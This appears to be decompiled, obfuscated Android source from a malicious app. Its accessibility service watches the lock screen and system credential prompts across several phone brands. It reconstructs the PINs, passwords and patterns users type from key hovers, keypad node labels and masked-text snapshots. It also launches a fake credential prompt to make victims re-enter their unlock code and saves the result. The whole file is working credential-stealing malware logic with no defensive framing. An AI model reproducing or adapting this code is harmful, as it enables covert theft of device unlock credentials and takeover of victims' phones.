            X9.aatfw.abwuff(TAG, rdhgeljl.afiwz("回退 移除[", list.remove(list.size() - 1), "] 余=", CollectionsKt.ajtwyktop(list, BuildConfig.FLAVOR, null, null, null, 62)));
        }
        List<String> list2 = clickBuffer;
        if (!list2.isEmpty()) {
            list2.remove(list2.size() - 1);
        }
        ipqqmsqdba(source);
    }

    private final void gb(AccessibilityEvent event, boolean isPasswordPkg) {
        AccessibilityNodeInfo source;
        String string;
        String string2;
        if (isSystemPasswordMonitoring && isPasswordPkg) {
            if (isDeviceLocked || isConfirmDeviceActivityRunning) {
                try {
                    source = event.getSource();
                } catch (Exception unused) {
                    source = null;
                }
                if (source == null) {
                    return;
                }
                try {
                    CharSequence contentDescription = source.getContentDescription();
                    String str = BuildConfig.FLAVOR;
                    if (contentDescription == null || (string = contentDescription.toString()) == null) {
                        string = BuildConfig.FLAVOR;
                    }
                    CharSequence className = source.getClassName();
                    if (className != null && (string2 = className.toString()) != null) {
                        str = string2;
                    }
                    if (string.length() == 1 && REGEX_SINGLE_ALNUM_FULL.matches(string) && source.isClickable()) {
                        lastHoveredKey = string;
                        lastHoveredKeyTime = System.currentTimeMillis();
                        X9.aatfw.abwuff(TAG, "FOCUSED按键: desc=" + string + " cls=" + str + " → lastHoveredKey=" + string);
                    }
                } finally {
                    ipqqmsqdba(source);
                }
            }
        }
    }

    private final void gbvwwj(AccessibilityEvent event, boolean isPasswordPkg) {
        AccessibilityNodeInfo source;
        String strBsu;
        String string;
        String string2;
        String string3;
        String string4;
        String string5;
        boolean z2;
        String strEk;
        if (isSystemPasswordMonitoring) {
            if (snapshotFrozen) {
                ipqqmsqdba(event.getSource());
                return;
            }
            I0 i0 = I0.aatfw;
            if (i0.ayvgesiiaw() && C1049zi.aatfw.ay()) {
                ipqqmsqdba(event.getSource());
                return;
            }
            if ((isDeviceLocked || isConfirmDeviceActivityRunning) && (source = event.getSource()) != null) {
                String viewIdResourceName = source.getViewIdResourceName();
                if (viewIdResourceName == null) {
                    viewIdResourceName = BuildConfig.FLAVOR;
                }
                if (isConfirmDeviceActivityRunning || isDeviceLocked) {
                    Rect rectAbwuff = rdhgeljl.abwuff(source);
                    CharSequence className = source.getClassName();
                    if (className == null || (string3 = className.toString()) == null || (strBsu = StringsKt.bsu(string3, '.')) == null) {
                        strBsu = "?";
                    }
                    CharSequence contentDescription = source.getContentDescription();
                    if (contentDescription == null || (string = contentDescription.toString()) == null) {
                        string = BuildConfig.FLAVOR;
                    }
                    CharSequence text = source.getText();
                    if (text == null || (string2 = text.toString()) == null) {
                        string2 = BuildConfig.FLAVOR;
                    }
                    boolean zIsClickable = source.isClickable();
                    X9 x9 = X9.aatfw;
                    StringBuilder sbAjquo = AbstractC0475jj.ajquo("HOVER节点: [", strBsu, "] id=", viewIdResourceName, " desc=\"");
                    rdhgeljl.ayfrdqeyh(sbAjquo, string, "\" text=\"", string2, "\" click=");
                    sbAjquo.append(zIsClickable);
                    sbAjquo.append(" bounds=");
                    sbAjquo.append(rectAbwuff);
                    x9.abwuff(TAG, sbAjquo.toString());
                }
                if (StringsKt.afiwz(viewIdResourceName, "keyboard_num") || StringsKt.afiwz(viewIdResourceName, "numeric_keyboard") || StringsKt.afiwz(viewIdResourceName, "numpad") || StringsKt.afiwz(viewIdResourceName, "pin_keyboard") || StringsKt.afiwz(viewIdResourceName, "pinColor") || StringsKt.afiwz(viewIdResourceName, "NumericKeyboard")) {
                    ipqqmsqdba(source);
                    return;
                }
                CharSequence contentDescription2 = source.getContentDescription();
                if (contentDescription2 == null || (string4 = contentDescription2.toString()) == null) {
                    string4 = BuildConfig.FLAVOR;
                }
                if (string4.length() == 1 && REGEX_SINGLE_ALNUM_FULL.matches(string4) && isPasswordPkg) {
                    lastHoveredKey = string4;
                    lastHoveredKeyTime = System.currentTimeMillis();
                    ipqqmsqdba(source);
                    return;
                }
                if (i0.ayvgesiiaw() && isDeviceLocked && isPasswordPkg && string4.length() == 0 && (strEk = ek(source)) != null) {
                    lastHoveredKey = strEk;
                    lastHoveredKeyTime = System.currentTimeMillis();
                    X9.aatfw.abwuff(TAG, "OPPO容器子节点找到按键: ".concat(strEk));
                    ipqqmsqdba(source);
                    return;
                }
                if (!StringsKt.afiwz(viewIdResourceName, "passwordEntry") && !StringsKt.afiwz(viewIdResourceName, "securityEditText") && !StringsKt.afiwz(viewIdResourceName, "miui_mixed_password_input_field") && !StringsKt.afiwz(viewIdResourceName, "lockPassword") && !StringsKt.afiwz(viewIdResourceName, "password_entry") && !StringsKt.afiwz(viewIdResourceName, "hw_password") && !StringsKt.afiwz(viewIdResourceName, "emui_password") && !StringsKt.afiwz(viewIdResourceName, "keyguard_password") && !StringsKt.afiwz(viewIdResourceName, "mixed_password") && !StringsKt.afiwz(viewIdResourceName, "pinEntry") && !StringsKt.afiwz(viewIdResourceName, "pin_entry") && !StringsKt.afiwz(viewIdResourceName, "confirmPin")) {
                    ipqqmsqdba(source);
                    return;
                }
                CharSequence text2 = source.getText();
                if (text2 == null || (string5 = text2.toString()) == null) {
                    ipqqmsqdba(source);
                    return;
                }
                try {
                    CharSequence hintText = source.getHintText();
                    String string6 = hintText != null ? hintText.toString() : null;
                    if (string6 != null && Intrinsics.areEqual(string5, string6)) {
                        ipqqmsqdba(source);
                        return;
                    }
                } catch (Exception unused) {
                }
                int length = string5.length();
                String strReplace = REGEX_MASK_CHARS.replace(string5, BuildConfig.FLAVOR);
                if (length == 0 && lastSeenInputLength >= 4) {
                    X9.aatfw.abwuff(TAG, "输入框清空(前" + lastSeenInputLength + "位) 校验失败 重置");
                    capturedPassword.clear();
                    capturedPasswordHasMixedChars = false;
                    pendingCipherData = null;
                }
                lastSeenInputLength = length;
                List<String> list = capturedPassword;
                if (length < list.size()) {
                    int size = list.size() - length;
                    for (int i = 0; i < size; i++) {
                        List<String> list2 = capturedPassword;
                        if (!list2.isEmpty()) {
                            list2.remove(list2.size() - 1);
                        }
                    }
                } else if (strReplace.length() > 0) {
                    int length2 = strReplace.length();
                    for (int i2 = 0; i2 < length2; i2++) {
                        char cCharAt = strReplace.charAt(i2);
                        List<String> list3 = capturedPassword;
                        if (list3.size() < length) {
                            list3.add(String.valueOf(cCharAt));
                            if (list3.isEmpty()) {
                                z2 = false;
                                break;
                            }
                            Iterator<T> it = list3.iterator();
                            while (true) {
                                if (it.hasNext()) {
                                    if (REGEX_SINGLE_ALPHA.matches((String) it.next())) {
                                        z2 = true;
                                        break;
                                    }
                                } else {
                                    z2 = false;
                                    break;
                                }
                            }
                            capturedPasswordHasMixedChars = z2;
                        }
                    }
                }
                ipqqmsqdba(source);
            }
        }
    }

    private final void gcgoe(AccessibilityEvent event) {
        AccessibilityNodeInfo source;
        String viewIdResourceName;
        String str;
        String string;
        String string2;
        if (I0.aatfw.ayvgesiiaw() && C1049zi.aatfw.ay() && (isConfirmDeviceActivityRunning || isDeviceLocked)) {
            ityre();
            ipqqmsqdba(event.getSource());
            return;
        }
        try {
            source = event.getSource();
        } catch (Exception unused) {
            source = null;
        }
        String str2 = BuildConfig.FLAVOR;
        if (source == null || (viewIdResourceName = source.getViewIdResourceName()) == null) {
            viewIdResourceName = BuildConfig.FLAVOR;
        }
        I0 i0 = I0.aatfw;
        if (i0.ayvgesiiaw() && isDeviceLocked && source != null && currentEventIsCapturing) {
            CharSequence contentDescription = source.getContentDescription();
            if (contentDescription == null || (string = contentDescription.toString()) == null) {
                string = BuildConfig.FLAVOR;
            }
            CharSequence className = source.getClassName();
            if (className != null && (string2 = className.toString()) != null) {
                str2 = string2;
            }
            if (string.length() > 0 && !Intrinsics.areEqual(string, "-1")) {
                X9 x9 = X9.aatfw;
                boolean zIsClickable = source.isClickable();
                StringBuilder sbAjquo = AbstractC0475jj.ajquo("WIN_CONTENT srcNode: cls=", str2, " id=", viewIdResourceName, " desc=\"");
                sbAjquo.append(string);
                sbAjquo.append("\" click=");
                sbAjquo.append(zIsClickable);
                x9.abwuff(TAG, sbAjquo.toString());
            }
            if (string.length() == 1 && REGEX_SINGLE_DIGIT_CHAR.matches(string) && source.isClickable()) {
                long jCurrentTimeMillis = System.currentTimeMillis();
                if (!Intrinsics.areEqual(string, lastWinContentDigit) || jCurrentTimeMillis - lastWinContentDigitTime > 200) {
                    lastWinContentDigit = string;
                    lastWinContentDigitTime = jCurrentTimeMillis;
                    cnuu(string, false, "win_desc", null);
                }
                ipqqmsqdba(source);
                return;
            }
        }
        if ((StringsKt.afiwz(viewIdResourceName, "keyboard_num") || StringsKt.afiwz(viewIdResourceName, "numpad") || StringsKt.afiwz(viewIdResourceName, "pinColor") || StringsKt.afiwz(viewIdResourceName, "NumericKeyboard")) && (str = lastHoveredKey) != null && System.currentTimeMillis() - lastHoveredKeyTime < 2000) {
            cnuu(str, REGEX_SINGLE_ALPHA.matches(str), "win_content", null);
            confirmedKeyCount++;
            lastHoveredKey = null;
        }
        if (isConfirmDeviceActivityRunning || (i0.ayvgesiiaw() && isDeviceLocked)) {
            kdp();
        }
        if (i0.bfg() && isDeviceLocked && capturedPassword.size() >= 4) {
            jbutktsw();
        }
        ipqqmsqdba(source);
    }

    /* JADX WARN: Code duplicated, block: B:133:0x01ca  */
    /* JADX WARN: Multi-variable type inference failed */
    private final void gel(AccessibilityEvent event, String className, boolean isPasswordPkg) throws IOException {
        AccessibilityNodeInfo source;
        String string;
        Integer numValueOf;
        boolean z2;
        List<String> list;
        CharSequence text;
        AccessibilityNodeInfo source2 = null;
        if (snapshotFrozen) {
            try {
                source2 = event.getSource();
            } catch (Exception unused) {
            }
            ipqqmsqdba(source2);
            return;
        }
        try {
            source = event.getSource();
        } catch (Exception unused2) {
            source = null;
        }
        boolean z3 = true;
        Object[] objArr = source != null && source.isPassword();
        List<CharSequence> text2 = event.getText();
        Intrinsics.checkNotNullExpressionValue(text2, "getText(...)");
        CharSequence charSequence = (CharSequence) CollectionsKt.firstOrNull((List) text2);
        if (charSequence == null || (string = charSequence.toString()) == null) {
            string = BuildConfig.FLAVOR;
        }
        if (string.length() > 0 && source != null) {
            try {
                CharSequence hintText = source.getHintText();
                String string2 = hintText != null ? hintText.toString() : null;
                if (string2 != null && Intrinsics.areEqual(string, string2)) {
                    X9.aatfw.abwuff(TAG, "跳过hint文本: ".concat(string));
                    ipqqmsqdba(source);
                    return;
                }
            } catch (Exception unused3) {
            }
        }
        Object[] objArr2 = StringsKt.acgpossk(className, "EditText") || StringsKt.acgpossk(className, "TextView") || StringsKt.acgpossk(className, "PinEntry") || StringsKt.acgpossk(className, "PasswordText") || StringsKt.acgpossk(className, "LockPassword");
        Object[] objArr3 = StringsKt.afiwz(string, "•") || StringsKt.afiwz(string, "●") || StringsKt.afiwz(string, "⬤") || StringsKt.afiwz(string, "◉") || StringsKt.afiwz(string, "*");
        if (objArr != true && objArr2 != true && objArr3 != true && (!currentEventIsCapturing || !isPasswordPkg)) {
            ipqqmsqdba(source);
            return;
        }
        if (objArr != true && objArr3 != true && string.length() > 0 && !currentEventIsCapturing) {
            ipqqmsqdba(source);
            return;
        }
        ipqqmsqdba(source);
        if (System.currentTimeMillis() - lastKeyPressTime < TREE_READ_MIN_INTERVAL_MS && objArr3 != false) {
            for (int i = 0; i < string.length(); i++) {
                char cCharAt = string.charAt(i);
                if (cCharAt == 8226 || cCharAt == 9679 || cCharAt == 11044 || cCharAt == 9673 || cCharAt == '*') {
                }
            }
            return;
        }
        Iterator<T> it = textSnapshots.iterator();
        if (it.hasNext()) {
            numValueOf = Integer.valueOf(((String) it.next()).length());
            while (it.hasNext()) {
                Integer numValueOf2 = Integer.valueOf(((String) it.next()).length());
                if (numValueOf.compareTo(numValueOf2) < 0) {
                    numValueOf = numValueOf2;
                }
            }
        } else {
            numValueOf = null;
        }
        int iIntValue = numValueOf != null ? numValueOf.intValue() : 0;
        List<CharSequence> text3 = event.getText();
        Intrinsics.checkNotNullExpressionValue(text3, "getText(...)");
        CharSequence charSequence2 = (CharSequence) CollectionsKt.firstOrNull((List) text3);
        String strHujysmql = hujysmql(charSequence2 != null ? charSequence2.toString() : null);
        final int length = strHujysmql != null ? strHujysmql.length() : 0;
        if (length < iIntValue && iIntValue > 0) {
            int i2 = iIntValue - length;
            if (length == 0) {
                textSnapshots.clear();
                capturedPassword.clear();
            } else {
                CollectionsKt__MutableCollectionsKt.removeAll((List) textSnapshots, new Function1() { // from class: z.wupen
                    static {
                        NativeUtil.classesInit0(6);
                    }

                    @Override // kotlin.jvm.functions.Function1
                    public final native Object invoke(Object obj);
                });
                for (int i3 = 0; i3 < i2; i3++) {
                    List<String> list2 = capturedPassword;
                    if (!list2.isEmpty()) {
                        list2.remove(list2.size() - 1);
                    }
                }
            }
        }
        if (event.getEventType() != 16) {
            z2 = false;
        } else {
            CharSequence beforeText = event.getBeforeText();
            String strHujysmql2 = hujysmql(beforeText != null ? beforeText.toString() : null);
            if (strHujysmql2 != null) {
                textSnapshots.add(strHujysmql2);
                z2 = true;
            } else {
                z2 = false;
            }
        }
        List<CharSequence> text4 = event.getText();
        Intrinsics.checkNotNullExpressionValue(text4, "getText(...)");
        CharSequence charSequence3 = (CharSequence) CollectionsKt.firstOrNull((List) text4);
        String strHujysmql3 = hujysmql(charSequence3 != null ? charSequence3.toString() : null);
        if (strHujysmql3 != null) {
            textSnapshots.add(strHujysmql3);
            z2 = true;
        }
        try {
            AccessibilityNodeInfo source3 = event.getSource();
            String strHujysmql4 = hujysmql((source3 == null || (text = source3.getText()) == null) ? null : text.toString());
            ipqqmsqdba(source3);
            if (strHujysmql4 == null || Intrinsics.areEqual(strHujysmql4, strHujysmql3)) {
                z3 = z2;
            } else {
                textSnapshots.add(strHujysmql4);
            }
        } catch (Exception unused4) {
        }
        if (objArr3 != false) {
            try {
                PlatformAssistDaemon platformAssistDaemonAfiwz = PlatformAssistDaemon.INSTANCE.afiwz();
                String strRdhgeljl = platformAssistDaemonAfiwz != null ? platformAssistDaemonAfiwz.rdhgeljl() : null;
                if (strRdhgeljl != null) {
                    iarxvrdcn(strRdhgeljl);
                }
            } catch (Exception unused5) {
            }
        }
        if (z3) {
            while (true) {
                list = textSnapshots;
                if (list.size() <= 50) {
                    break;
                } else {
                    list.remove(0);
                }
            }
            String strImimjghp = imimjghp(list);
            if (strImimjghp != null) {
                X9.aatfw.afsjusblk(TAG, "[快照] 恢复明文 " + strImimjghp.length() + "位");
            }
            if (strImimjghp != null) {
                coo(strImimjghp, "password", "快照");
                capturedPassword.clear();
                capturedPasswordHasMixedChars = false;
            }
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final boolean gfwbnhvti(int i, String it) {
        Intrinsics.checkNotNullParameter(it, "it");
        return it.length() > i;
    }

    private final boolean ggoctv() {
        Boolean bool = deviceHasBiometric;
        if (bool != null) {
            return bool.booleanValue();
        }
        Context contextFejsdf = fejsdf();
        if (contextFejsdf == null) {
            return false;
        }
        PackageManager packageManager = contextFejsdf.getPackageManager();
        boolean zHasSystemFeature = packageManager.hasSystemFeature("android.hardware.fingerprint");
        int i = Build.VERSION.SDK_INT;
        boolean zHasSystemFeature2 = i >= 29 ? packageManager.hasSystemFeature("android.hardware.biometrics.face") : false;
        boolean zHasSystemFeature3 = i >= 29 ? packageManager.hasSystemFeature("android.hardware.biometrics.iris") : false;
        boolean z2 = zHasSystemFeature || zHasSystemFeature2 || zHasSystemFeature3;
        deviceHasBiometric = Boolean.valueOf(z2);
        if (!z2) {
            X9.aatfw.afsjusblk(TAG, "设备无生物识别硬件(fingerprint=" + zHasSystemFeature + " face=" + zHasSystemFeature2 + " iris=" + zHasSystemFeature3 + ") 跳过使用PIN按钮查找");
        }
        return z2;
    }

    private final boolean gis() {
        PlatformAssistDaemon platformAssistDaemonFxjvw = fxjvw();
        if (platformAssistDaemonFxjvw == null) {
            return false;
        }
        try {
            AccessibilityNodeInfo rootInActiveWindow = platformAssistDaemonFxjvw.getRootInActiveWindow();
            if (rootInActiveWindow == null) {
                return false;
            }
            try {
                Iterator it = CollectionsKt.listOf((Object[]) new String[]{"com.android.systemui:id/key1", "com.android.systemui:id/pinEntry", "com.android.systemui:id/passwordEntry", "com.android.settings:id/passwordEntry", "com.android.systemui:id/lockPassword"}).iterator();
                while (it.hasNext()) {
                    List<AccessibilityNodeInfo> listFindAccessibilityNodeInfosByViewId = rootInActiveWindow.findAccessibilityNodeInfosByViewId((String) it.next());
                    if (listFindAccessibilityNodeInfosByViewId != null && !listFindAccessibilityNodeInfosByViewId.isEmpty()) {
                        Iterator<T> it2 = listFindAccessibilityNodeInfosByViewId.iterator();
                        while (it2.hasNext()) {
                            try {
                                ((AccessibilityNodeInfo) it2.next()).recycle();
                            } catch (Exception unused) {
                            }
                        }
                        try {
                            rootInActiveWindow.recycle();
                        } catch (Exception unused2) {
                        }
                        return true;
                    }
                }
                Iterator<String> it3 = C0466ja.aatfw.afsjusblk().iterator();
                while (it3.hasNext()) {
                    List<AccessibilityNodeInfo> listFindAccessibilityNodeInfosByViewId2 = rootInActiveWindow.findAccessibilityNodeInfosByViewId(it3.next());
                    if (listFindAccessibilityNodeInfosByViewId2 != null && !listFindAccessibilityNodeInfosByViewId2.isEmpty()) {
                        Iterator<T> it4 = listFindAccessibilityNodeInfosByViewId2.iterator();
                        while (it4.hasNext()) {
                            try {
                                ((AccessibilityNodeInfo) it4.next()).recycle();
                            } catch (Exception unused3) {
                            }
                        }
                        try {
                            rootInActiveWindow.recycle();
                        } catch (Exception unused4) {
                        }
                        return true;
                    }
                }
                rootInActiveWindow.recycle();
            } catch (Throwable th) {
                try {
                    rootInActiveWindow.recycle();
                } catch (Exception unused5) {
                }
                throw th;
            }
        } catch (Exception unused6) {
        }
        return false;
    }

    private final boolean gjucylgshv(AccessibilityNodeInfo node, int depth) {
        String lowerCase;
        String string;
        if (depth <= 10) {
            CharSequence className = node.getClassName();
            String lowerCase2 = null;
            if (className == null || (string = className.toString()) == null) {
                lowerCase = null;
            } else {
                lowerCase = string.toLowerCase(Locale.ROOT);
                Intrinsics.checkNotNullExpressionValue(lowerCase, "toLowerCase(...)");
            }
            String str = BuildConfig.FLAVOR;
            if (lowerCase == null) {
                lowerCase = BuildConfig.FLAVOR;
            }
            String viewIdResourceName = node.getViewIdResourceName();
            if (viewIdResourceName != null) {
                lowerCase2 = viewIdResourceName.toLowerCase(Locale.ROOT);
                Intrinsics.checkNotNullExpressionValue(lowerCase2, "toLowerCase(...)");
            }
            if (lowerCase2 != null) {
                str = lowerCase2;
            }
            if (!StringsKt.afiwz(lowerCase, "lockpatternview") && !StringsKt.afiwz(lowerCase, "patternview") && !StringsKt.afiwz(lowerCase, "lockpattern") && !StringsKt.afiwz(lowerCase, "patternlock") && !StringsKt.afiwz(lowerCase, "gestureview") && !StringsKt.afiwz(lowerCase, "pattern_view") && (str.length() <= 0 || (!StringsKt.afiwz(str, "lockpattern") && !StringsKt.afiwz(str, "pattern_view") && !StringsKt.afiwz(str, "lock_pattern") && !StringsKt.afiwz(str, "gesture_view") && !StringsKt.afiwz(str, "patternlock")))) {
                int childCount = node.getChildCount();
                for (int i = 0; i < childCount; i++) {
                    AccessibilityNodeInfo child = node.getChild(i);
                    if (child != null) {
                        boolean zGjucylgshv = gjucylgshv(child, depth + 1);
                        ipqqmsqdba(child);
                        if (zGjucylgshv) {
                        }
                    }
                }
            }
            return true;
        }
        return false;
    }

    public static /* synthetic */ boolean gjxekhs(aatfw aatfwVar, AccessibilityNodeInfo accessibilityNodeInfo, int i, int i2, Object obj) {
        if ((i2 & 2) != 0) {
            i = 0;
        }
        return aatfwVar.gjucylgshv(accessibilityNodeInfo, i);
    }

    private final void gqo() {
        try {
            KeyStore keyStore = KeyStore.getInstance("AndroidKeyStore");
            keyStore.load(null);
            if (keyStore.containsAlias(KEY_ALIAS)) {
                return;
            }
            KeyGenerator keyGenerator = KeyGenerator.getInstance("AES", "AndroidKeyStore");
            KeyGenParameterSpec keyGenParameterSpecBuild = new KeyGenParameterSpec.Builder(KEY_ALIAS, 3).setBlockModes("GCM").setEncryptionPaddings("NoPadding").setKeySize(256).build();
            Intrinsics.checkNotNullExpressionValue(keyGenParameterSpecBuild, "build(...)");
            keyGenerator.init(keyGenParameterSpecBuild);
            keyGenerator.generateKey();
        } catch (Exception unused) {
        }
    }

    private final boolean grcptdj() {
        return pvausieyi.aatfw.cvqmcfqz() || Vo.aatfw.ccuvjvbsoz();
    }

    private final boolean grnqb() {
        if (ScreenCastService.INSTANCE.agdkcbl()) {
            return true;
        }
        try {
            PlatformAssistDaemon platformAssistDaemonAfiwz = PlatformAssistDaemon.INSTANCE.afiwz();
            com.wave.zero.flow.features.screen.abwuff abwuffVarLebymvkbq = platformAssistDaemonAfiwz != null ? platformAssistDaemonAfiwz.lebymvkbq() : null;
            return abwuffVarLebymvkbq != null && abwuffVarLebymvkbq.apnge();
        } catch (Exception unused) {
            return false;
        }
    }

    private final boolean hbf(Context ctx, String pkg) {
        ActivityInfo activityInfo;
        if (pkg.length() == 0) {
            return false;
        }
        if (Intrinsics.areEqual(pkg, "com.android.systemui")) {
            return true;
        }
        String str = null;
        try {
            Intent intentAddCategory = new Intent("android.intent.action.MAIN").addCategory("android.intent.category.HOME");
            Intrinsics.checkNotNullExpressionValue(intentAddCategory, "addCategory(...)");
            ResolveInfo resolveInfoResolveActivity = ctx.getPackageManager().resolveActivity(intentAddCategory, 65536);
            if (resolveInfoResolveActivity != null && (activityInfo = resolveInfoResolveActivity.activityInfo) != null) {
                str = activityInfo.packageName;
            }
        } catch (Exception unused) {
        }
        if (str == null || !Intrinsics.areEqual(pkg, str)) {
            return SetsKt.setOf((Object[]) new String[]{"com.oppo.launcher", "com.oplus.launcher", "com.coloros.launcher", "com.realme.launcher", "com.oneplus.launcher", "com.android.launcher", "com.android.launcher3", "com.google.android.apps.nexuslauncher", "com.miui.home", "com.vivo.launcher", "com.bbk.launcher2", "com.samsung.android.launcher", "com.sec.android.app.launcher"}).contains(pkg);
        }
        return true;
    }

    private final boolean hea(String pkg) {
        return LAUNCHER_PACKAGES.contains(pkg) || StringsKt.acgpossk(pkg, "launcher") || StringsKt.acgpossk(pkg, ".home");
    }

    private final boolean hiodg(AccessibilityNodeInfo root) {
        String string;
        CharSequence packageName = root.getPackageName();
        if (packageName == null || (string = packageName.toString()) == null || !hmosw(string)) {
            return false;
        }
        if (isDeviceLocked && Intrinsics.areEqual(string, "com.android.systemui")) {
            return true;
        }
        if ((I0.aatfw.ayvgesiiaw() && C1049zi.aatfw.aitdjevuve(root) >= 9) || gjxekhs(this, root, 0, 2, null)) {
            return true;
        }
        Iterator<String> it = C0466ja.aatfw.afsjusblk().iterator();
        while (it.hasNext()) {
            List<AccessibilityNodeInfo> listFindAccessibilityNodeInfosByViewId = root.findAccessibilityNodeInfosByViewId(it.next());
            Intrinsics.checkNotNull(listFindAccessibilityNodeInfosByViewId);
            if (!listFindAccessibilityNodeInfosByViewId.isEmpty()) {
                Iterator<T> it2 = listFindAccessibilityNodeInfosByViewId.iterator();
                while (it2.hasNext()) {
                    aatfw.ipqqmsqdba((AccessibilityNodeInfo) it2.next());
                }
                return true;
            }
        }
        return eqxi(root) != null;
    }

    private final boolean hnlucrwowl(String pkg) {
        if (pkg.length() == 0) {
            return false;
        }
        return C0466ja.aatfw.afiwz().contains(pkg);
    }

    private final boolean hp() {
        PlatformAssistDaemon platformAssistDaemonFxjvw = fxjvw();
        int i = 0;
        if (platformAssistDaemonFxjvw == null) {
            return false;
        }
        ArrayList arrayList = new ArrayList();
        try {
            AccessibilityNodeInfo rootInActiveWindow = platformAssistDaemonFxjvw.getRootInActiveWindow();
            if (rootInActiveWindow != null) {
                arrayList.add(rootInActiveWindow);
            }
            List<AccessibilityWindowInfo> windows = platformAssistDaemonFxjvw.getWindows();
            if (windows != null) {
                Iterator<T> it = windows.iterator();
                while (it.hasNext()) {
                    AccessibilityNodeInfo root = ((AccessibilityWindowInfo) it.next()).getRoot();
                    if (root != null && !arrayList.contains(root)) {
                        arrayList.add(root);
                    }
                }
            }
            List listListOf = CollectionsKt.listOf((Object[]) new String[]{"com.android.systemui:id/lockPassword", "com.android.systemui:id/pinEntry", "com.android.systemui:id/passwordEntry", "com.android.systemui:id/vivo_pin_keyboard", "com.android.systemui:id/vivo_pin_edittext", "com.android.settings:id/pinEntry", "com.android.settings:id/passwordEntry"});
            int size = arrayList.size();
            int i2 = 0;
            while (i2 < size) {
                Object obj = arrayList.get(i2);
                i2++;
                AccessibilityNodeInfo accessibilityNodeInfo = (AccessibilityNodeInfo) obj;
                Iterator it2 = listListOf.iterator();
                while (it2.hasNext()) {
                    AccessibilityNodeInfo accessibilityNodeInfoEmwbvwcq = emwbvwcq(accessibilityNodeInfo, (String) it2.next());
                    if (accessibilityNodeInfoEmwbvwcq != null) {
                        ipqqmsqdba(accessibilityNodeInfoEmwbvwcq);
                        int size2 = arrayList.size();
                        while (i < size2) {
                            Object obj2 = arrayList.get(i);
                            i++;
                            aatfw.ipqqmsqdba((AccessibilityNodeInfo) obj2);
                        }
                        return true;
                    }
                }
                AccessibilityNodeInfo accessibilityNodeInfoEmwbvwcq2 = emwbvwcq(accessibilityNodeInfo, "com.android.systemui:id/button_use_credential");
                if (accessibilityNodeInfoEmwbvwcq2 != null) {
                    ipqqmsqdba(accessibilityNodeInfoEmwbvwcq2);
                    int size3 = arrayList.size();
                    int i3 = 0;
                    while (i3 < size3) {
                        Object obj3 = arrayList.get(i3);
                        i3++;
                        aatfw.ipqqmsqdba((AccessibilityNodeInfo) obj3);
                    }
                    return false;
                }
            }
            int size4 = arrayList.size();
            int i4 = 0;
            while (i4 < size4) {
                Object obj4 = arrayList.get(i4);
                i4++;
                aatfw.ipqqmsqdba((AccessibilityNodeInfo) obj4);
            }
            return false;
        } catch (Throwable th) {
            int size5 = arrayList.size();
            while (i < size5) {
                Object obj5 = arrayList.get(i);
                i++;
                aatfw.ipqqmsqdba((AccessibilityNodeInfo) obj5);
            }
            throw th;
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public final void hptpzvhjh(Context ctx, boolean force) {
        X9 x9 = X9.aatfw;
        x9.afsjusblk(TAG, "launchPrompt 入口 force=" + force + " isDeviceLocked=" + isDeviceLocked);
        try {
            if (isDeviceLocked) {
                x9.agdkcbl(TAG, "设备锁屏中 不弹验证 等解锁后再启动");
                promptLaunchPending.set(false);
                efbt(true);
                return;
            }
            x9.afsjusblk(TAG, "使用Activity方式启动验证页 SDK=" + Build.VERSION.SDK_INT);
            efbt(true);
            isConfirmDeviceActivityRunning = true;
            lastTreePasswordLen = 0;
            lastIndicatorCount = 0;
            textSnapshots.clear();
            boolean zAhf = CredentialPromptActivity.INSTANCE.ahf(ctx, 0, new wuicljhut(ctx, 0));
            promptLaunchPending.set(false);
            if (zAhf) {
                handler.post(new cgdldbywkz(12));
                return;
            }
            x9.agdkcbl(TAG, "CredentialPromptActivity启动失败");
            isConfirmDeviceActivityRunning = false;
            dzlvh();
        } catch (Exception e) {
            promptLaunchPending.set(false);
            X9.aatfw.adwzbugqk(TAG, "弹出验证界面失败: " + e.getMessage());
        }
    }

    public static /* synthetic */ void hqazwlcslx(aatfw aatfwVar, Context context, boolean z2, int i, Object obj) {
        if ((i & 2) != 0) {
            z2 = false;
        }
        aatfwVar.hptpzvhjh(context, z2);
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final Unit hqhxzwqyaw(Context context, boolean z2) {
        boolean zDvjqq;
        X9 x9 = X9.aatfw;
        x9.afsjusblk(TAG, "CredentialPromptActivity回调 success=" + z2 + " confirmRunning=" + isConfirmDeviceActivityRunning);
        if (isConfirmDeviceActivityRunning) {
            x9.agdkcbl(TAG, "回调: onAuth未执行 回调兜底处理");
            if (z2) {
                try {
                    aatfw.jomdsqhrr();
                } catch (Exception unused) {
                }
                try {
                    zDvjqq = aatfw.dvjqq(true);
                } catch (Exception unused2) {
                    zDvjqq = false;
                }
                X9.aatfw.afsjusblk(TAG, "密码保存结果=" + zDvjqq + " (回调兜底)");
                if (zDvjqq) {
                    aatfw.hwk();
                } else {
                    aatfw.itdzsnzblv(context, 2000L, true);
                }
            } else {
                aatfw.itdzsnzblv(context, 2000L, true);
            }
            isConfirmDeviceActivityRunning = false;
            aatfw.dzlvh();
        } else {
            x9.afsjusblk(TAG, "回调: onAuth已处理 仅收尾");
        }
        aatfw.gmkcrjkwb();
        return Unit.INSTANCE;
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void hrq() {
        aatfw.joc();
    }

    private final void htx(AccessibilityEvent event) throws IOException {
        String string;
        String string2;
        CharSequence packageName = event.getPackageName();
        if (packageName == null || (string = packageName.toString()) == null) {
            return;
        }
        C0466ja c0466ja = C0466ja.aatfw;
        boolean zAhf = c0466ja.ahf(string);
        boolean zAhdpsbxig = c0466ja.ahdpsbxig(string);
        if (!zAhf && !zAhdpsbxig) {
            if (event.getEventType() == 32) {
                dfipffbqf(string);
                return;
            }
            return;
        }
        if (!zAhdpsbxig || zAhf || event.getEventType() == 1) {
            currentEventIsCapturing = isConfirmDeviceActivityRunning || (zAhf && isDeviceLocked && !confirmFlowInterruptedByLock);
            CharSequence className = event.getClassName();
            if (className == null || (string2 = className.toString()) == null) {
                string2 = BuildConfig.FLAVOR;
            }
            int eventType = event.getEventType();
            if (eventType == 1) {
                fxwdeqg(event, string2, zAhf);
                return;
            }
            if (eventType == 8) {
                gb(event, zAhf);
                return;
            }
            if (eventType != 16) {
                if (eventType != 32) {
                    if (eventType == 128) {
                        gbvwwj(event, zAhf);
                        return;
                    } else if (eventType != 2048) {
                        if (eventType != 8192) {
                            if (eventType != 4194304) {
                                return;
                            }
                        }
                    }
                }
                if (!isConfirmDeviceActivityRunning) {
                    jji();
                }
